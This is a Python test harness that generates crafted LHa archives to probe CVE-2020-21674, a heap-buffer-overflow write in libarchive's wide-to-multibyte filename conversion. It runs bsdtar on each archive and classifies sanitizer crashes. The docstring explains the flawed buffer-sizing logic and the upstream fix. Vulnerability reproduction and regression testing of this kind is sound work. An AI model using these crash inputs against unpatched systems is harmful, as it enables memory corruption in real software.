#!/usr/bin/env python3
"""Generate and run LHa archives that probe the WCS->MBS buffer-sizing
invariant of libarchive.cve-2020-21674.

The reported failure is a heap-buffer-overflow WRITE in
archive_string_append_from_wcs (libarchive/archive_string.c), reached from
archive_mstring_get_mbs <- archive_entry_pathname while bsdtar lists an LHa
entry whose pathname was set as a wide string.  The conversion loop is:

    if (archive_string_ensure(as, as->length + len + 1) == NULL) ...
    p = as->s + as->length;
    end = as->s + as->buffer_length - MB_CUR_MAX - 1;
    while (*w != L'\\0' && len > 0) {
        if (p >= end) {
            as->length = p - as->s;
            as->s[as->length] = '\\0';
            if (archive_string_ensure(as, as->length + len * 2 + 1) == NULL) ...
            p = as->s + as->length;
            end = as->s + as->buffer_length - MB_CUR_MAX - 1;
        }
        n = wcrtomb(p, *w++, &shift_state);   /* writes up to MB_CUR_MAX bytes */
        ... p += n; len--;
    }
    as->length = p - as->s;
    as->s[as->length] = '\\0';

archive_string_ensure returns the buffer unchanged when the current
buffer_length already satisfies the request (`if (as->s && s <=
as->buffer_length) return as;`).  So when the in-loop request
`as->length + len * 2 + 1` is <= the current buffer_length, the re-allocation
is a no-op, yet `end` is set to buffer_length - MB_CUR_MAX - 1 as if
MB_CUR_MAX slack had been reserved.  When `len * 2 < MB_CUR_MAX` (for
MB_CUR_MAX == 6 that is len <= 2) and the buffer is nearly full, there is
less than MB_CUR_MAX+1 bytes of real slack beyond `as->length`: the following
wcrtomb writes and the trailing `as->s[as->length] = '\\0'` run off the end.

Invariant probed: at the in-loop re-allocation the buffer must guarantee
buffer_length >= as->length + MB_CUR_MAX + 1, so that one more multibyte
character (up to MB_CUR_MAX bytes) plus the NUL terminator stay in bounds.
The developer patch changes the request to
`as->length + max(len * 2, (size_t)MB_CUR_MAX) + 1`, which restores that
guarantee for every remaining count.

The wide pathname is controlled through an EXT_UTF16_FILENAME (0x44) extended
header of a header-level-2 LHa entry: its data is raw UTF-16LE, decoded to the
wide pathname, so the case picks the exact codepoint sequence (hence the exact
wcrtomb byte-length per character) that archive_string_append_from_wcs sees.

Usage:
  python3 wcsmbs_cases.py list
  python3 wcsmbs_cases.py run [--dir DIR] [--bsdtar PATH] [--poc PATH]
  python3 wcsmbs_cases.py write --dir DIR

`run` writes each archive, runs `<bsdtar> -tf <file>`, and prints one line
`<case> <RESULT>` plus a final `summary:` line.  RESULT is ASAN (a sanitizer
report), INV (the WCSMBS-INVARIANT marker of scripts/wcsmbs_invariant.diff),
WRONG (the listed pathname differs from the expected decoding) or OK.  The
oracle is the UTF-16LE -> wide -> current-locale-MBS decoding: a well-formed
entry must list its pathname without an out-of-bounds write.
"""
import argparse
import os
import struct
import subprocess
import sys

# ---- LHa level-2 header construction ---------------------------------------
EXT_HEADER_CRC = 0x00
EXT_UTF16_FILENAME = 0x44


def crc16(crc, buf):
    """LHa CRC-16 (reflected poly 0xA001, init 0); matches lha_crc16."""
    for b in buf:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA001 if (crc & 1) else (crc >> 1)
    return crc & 0xFFFF


def ext_block(etype, data):
    """One level-2 extended block: <size le16><type><data>, size incl. all."""
    size = 2 + 1 + len(data)
    return struct.pack("<H", size) + bytes([etype]) + data


def header_crc_over(fixed, blocks):
    """Replicate the header CRC the reader computes (CRC field read as zero)."""
    c = crc16(0, fixed)
    for etype, data in blocks:
        blk = ext_block(etype, data)
        if etype != EXT_HEADER_CRC:
            c = crc16(c, blk)
        else:
            c = crc16(c, blk[:3])        # size + type
            c = crc16(c, b"\x00\x00")    # CRC value as zero
            c = crc16(c, blk[5:])        # data after the 2-byte CRC
    c = crc16(c, b"\x00\x00")            # terminating zero size field
    return c


def build_level2_utf16(utf16le, comp=0, orig=0, method=b"-lh0-", filecrc=0):
    """Header-level-2 LHa entry whose filename is the given UTF-16LE bytes."""
    blocks = [(EXT_UTF16_FILENAME, utf16le),
              (EXT_HEADER_CRC, b"\x00\x00")]
    ext = b"".join(ext_block(t, d) for t, d in blocks) + struct.pack("<H", 0)
    header_size = 24 + len(ext)
    fixed = bytearray(24)
    struct.pack_into("<H", fixed, 0, header_size)
    fixed[2:7] = method
    struct.pack_into("<I", fixed, 7, comp & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 11, orig & 0xFFFFFFFF)
    struct.pack_into("<I", fixed, 15, 0)       # mtime
    fixed[19] = 0x20                            # attribute
    fixed[20] = 2                              # header level
    struct.pack_into("<H", fixed, 21, filecrc)
    hc = header_crc_over(bytes(fixed), blocks)
    blocks[1] = (EXT_HEADER_CRC, struct.pack("<H", hc))
    ext = b"".join(ext_block(t, d) for t, d in blocks) + struct.pack("<H", 0)
    return bytes(fixed) + ext


def utf16le(codepoints):
    out = b""
    for cp in codepoints:
        if cp <= 0xFFFF:
            out += struct.pack("<H", cp)
        else:
            v = cp - 0x10000
            out += struct.pack("<H", 0xD800 | (v >> 10))
            out += struct.pack("<H", 0xDC00 | (v & 0x3FF))
    return out


# codepoints whose UTF-16LE first byte is non-zero (the reader rejects a
# filename whose first byte is 0) and whose UTF-8 byte length is as named.
CP1 = 0x0041    # 'A'      -> 1 UTF-8 byte
CP2 = 0x0101    # U+0101   -> 2 UTF-8 bytes (the PoC's leading char)
CP3 = 0x0801    # U+0801   -> 3 UTF-8 bytes
CP4 = 0x10401   # U+10401  -> 4 UTF-8 bytes (surrogate pair, first byte 0x01)
CPEND3 = 0x3231  # U+3231  -> 3 UTF-8 bytes (one of the PoC's two tail chars)


def utf8len(cp):
    if cp <= 0x7F:
        return 1
    if cp <= 0x7FF:
        return 2
    if cp <= 0xFFFF:
        return 3
    return 4


# ---- the case set -----------------------------------------------------------
# Each case: name -> list of codepoints forming the wide pathname.
def case_table():
    cases = {}
    # tail3: N leading 2-byte chars then two 3-byte chars (the PoC shape).
    # The PoC is 33 leading 2-byte + 2 tail 3-byte (len 35).  Sweep N to find
    # the boundary where the trailing no-op re-alloc leaves < MB_CUR_MAX slack.
    for n in (29, 30, 31, 32, 33, 34, 35, 40):
        cases[f"tail3_{n}"] = [CP2] * n + [CPEND3, CPEND3]
    # all one width, sweeping the count across the 32/64-byte buffer steps.
    for n in (3, 15, 16, 31, 32, 33, 63, 64, 65):
        cases[f"w2_{n}"] = [CP2] * n            # all 2-byte chars
    for n in (3, 10, 11, 21, 22, 42, 43):
        cases[f"w3_{n}"] = [CP3] * n            # all 3-byte chars
    for n in (2, 3, 8, 15, 16, 17, 32):
        cases[f"w4_{n}"] = [CP4] * n            # all 4-byte chars
    # all-ASCII: 1-byte chars never need MB_CUR_MAX slack; sweep across steps.
    for n in (31, 32, 33, 63, 64, 65, 200):
        cases[f"ascii_{n}"] = [CP1] * n
    # tiny: very short names (len <= 2) that fit in the 32-byte minimum buffer.
    cases["one4"] = [CP4]
    cases["two4"] = [CP4, CP4]
    cases["one3"] = [CP3]
    cases["one2"] = [CP2]
    return cases


def expected_mbs(codepoints):
    return "".join(chr(cp) for cp in codepoints).encode("utf-8")


def token(cls):
    return "WCSMBS-INVARIANT" if cls == "INV" else cls


def classify(stdout, text, expect):
    if "AddressSanitizer" in text or "runtime error:" in text:
        return "ASAN"
    if "WCSMBS-INVARIANT" in text:
        return "INV"
    listed = stdout.rstrip(b"\n")
    return "OK" if listed == expect else "WRONG"


def run(args):
    cases = case_table()
    os.makedirs(args.dir, exist_ok=True)
    if args.raw_dir:
        os.makedirs(args.raw_dir, exist_ok=True)
    env = dict(os.environ, LANG="C.UTF-8", LC_ALL="")
    results = []
    counts = {"OK": 0, "WRONG": 0, "ASAN": 0, "INV": 0}

    def save_raw(name, p, cls):
        if not args.raw_dir:
            return
        if cls not in ("ASAN", "INV") and not args.raw_all:
            return
        with open(os.path.join(args.raw_dir, name + ".log"), "wb") as fh:
            fh.write(b"$ bsdtar -tf <%s>\n--- stdout ---\n" % name.encode())
            fh.write(p.stdout)
            fh.write(b"\n--- stderr ---\n")
            fh.write(p.stderr)

    for name, cps in cases.items():
        data = build_level2_utf16(utf16le(cps))
        path = os.path.join(args.dir, name + ".lha")
        with open(path, "wb") as fh:
            fh.write(data)
        p = subprocess.run([args.bsdtar, "-tf", path], env=env,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           timeout=args.timeout)
        text = (p.stdout + p.stderr).decode("latin-1")
        cls = classify(p.stdout, text, expected_mbs(cps))
        counts[cls] += 1
        save_raw(name, p, cls)
        detail = "" if cls in ("OK", "INV", "ASAN") else \
            " got=%r" % (p.stdout[:48],)
        results.append(f"{name} {token(cls)}{detail}")
    if args.poc and os.path.exists(args.poc):
        p = subprocess.run([args.bsdtar, "-tf", args.poc], env=env,
                           stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           timeout=args.timeout)
        text = (p.stdout + p.stderr).decode("latin-1")
        cls = classify(p.stdout, text, None)
        # the PoC has no fixed expected name; OK only if it neither crashes
        # nor fires the marker.
        if cls == "WRONG":
            cls = "OK"
        counts[cls] += 1
        save_raw("poc", p, cls)
        results.append(f"poc {token(cls)}")
    for line in results:
        print(line)
    n = len(results)
    print("summary: %d cases; %d OK, %d WRONG, %d ASAN, %d INV" %
          (n, counts["OK"], counts["WRONG"], counts["ASAN"], counts["INV"]))


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    sub.add_parser("list")
    for cmd in ("run", "write"):
        pr = sub.add_parser(cmd)
        pr.add_argument("--dir", default="/tmp/wcsmbs_cases")
        pr.add_argument("--bsdtar", default="/src/libarchive/bsdtar")
        pr.add_argument("--poc", default="/testcase/crash-file")
        pr.add_argument("--timeout", type=int, default=60)
        pr.add_argument("--raw-dir", default="")
        pr.add_argument("--raw-all", action="store_true")
    a = ap.parse_args()
    if a.cmd == "list":
        for name, cps in case_table().items():
            widths = [utf8len(cp) for cp in cps]
            print(f"{name}\tlen={len(cps)}\tutf8_bytes={sum(widths)}\twidths={widths[:6]}{'...' if len(widths) > 6 else ''}")
        print("poc\t(dataset /testcase/crash-file)")
    elif a.cmd == "write":
        os.makedirs(a.dir, exist_ok=True)
        for name, cps in case_table().items():
            with open(os.path.join(a.dir, name + ".lha"), "wb") as fh:
                fh.write(build_level2_utf16(utf16le(cps)))
        print(f"wrote {len(case_table())} archives to {a.dir}")
    else:
        run(a)


if __name__ == "__main__":
    main()
